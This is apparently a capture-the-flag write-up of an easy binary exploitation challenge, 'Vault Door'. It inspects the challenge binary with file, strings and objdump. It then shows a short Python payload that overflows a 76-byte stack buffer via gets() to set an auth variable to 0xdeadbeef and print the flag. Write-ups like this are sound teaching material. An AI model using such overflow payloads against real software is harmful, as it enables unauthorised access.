# Vault Door

> **Solved by:** DR.5TR4NG3.exe ([**Parag Patel**](https://www.linkedin.com/in/paragpatel-soc))  
> **Team name:** AV3NG3RS.exe  
> **Site:** [av3ng3rs-exe.vercel.app](https://av3ng3rs-exe.vercel.app/)

**Category:** Binary Exploitation (Easy, 100 pts)

## Challenge

An old internal security utility was discovered on a decommissioned server. It's supposed to validate access codes for the secret vault — but the developer left a dangerous bug inside.

Hint: What is buffer overflow vulnerability?

## Steps

### Step 1: Identify the file

```
file vaultcheck
```

Confirms it's a 64-bit Linux ELF executable.

### Step 2: Check strings

```
strings -n 4 vaultcheck
```

Shows a call to `gets()` — an unsafe function with no bounds checking — plus a reference to an `auth` check and an XOR-encoded flag string.

### Step 3: Disassemble the binary

```
objdump -d -M intel vaultcheck
```

Inside `vuln()`, the input buffer is 76 bytes (`0x4c`) on the stack, sitting directly before a 4-byte `auth` variable. `main()` calls `print_flag()` only if `auth == 0xdeadbeef`.

### Step 4: Build the overflow payload

Fill the 76-byte buffer, then overwrite `auth` with `0xdeadbeef` (little-endian):

```python
import sys
sys.stdout.buffer.write(b'A' * 76 + bytes.fromhex('efbeadde'))
```

### Step 5: Trigger it

```
./vaultcheck < payload.bin
```

`auth` gets overwritten, the check passes, and `print_flag()` runs — which just XORs a stored buffer with `0x5A` to reveal the flag.

### Step 6: Get the flag

```
H4S-CTF{....}
```

## What I learned

An unbounded `gets()` call lets you walk straight past a stack buffer into an adjacent variable. Mapping out stack layout in the disassembly (buffer size + offset to the next variable) is all it takes to build a working overflow payload.

---

**End**
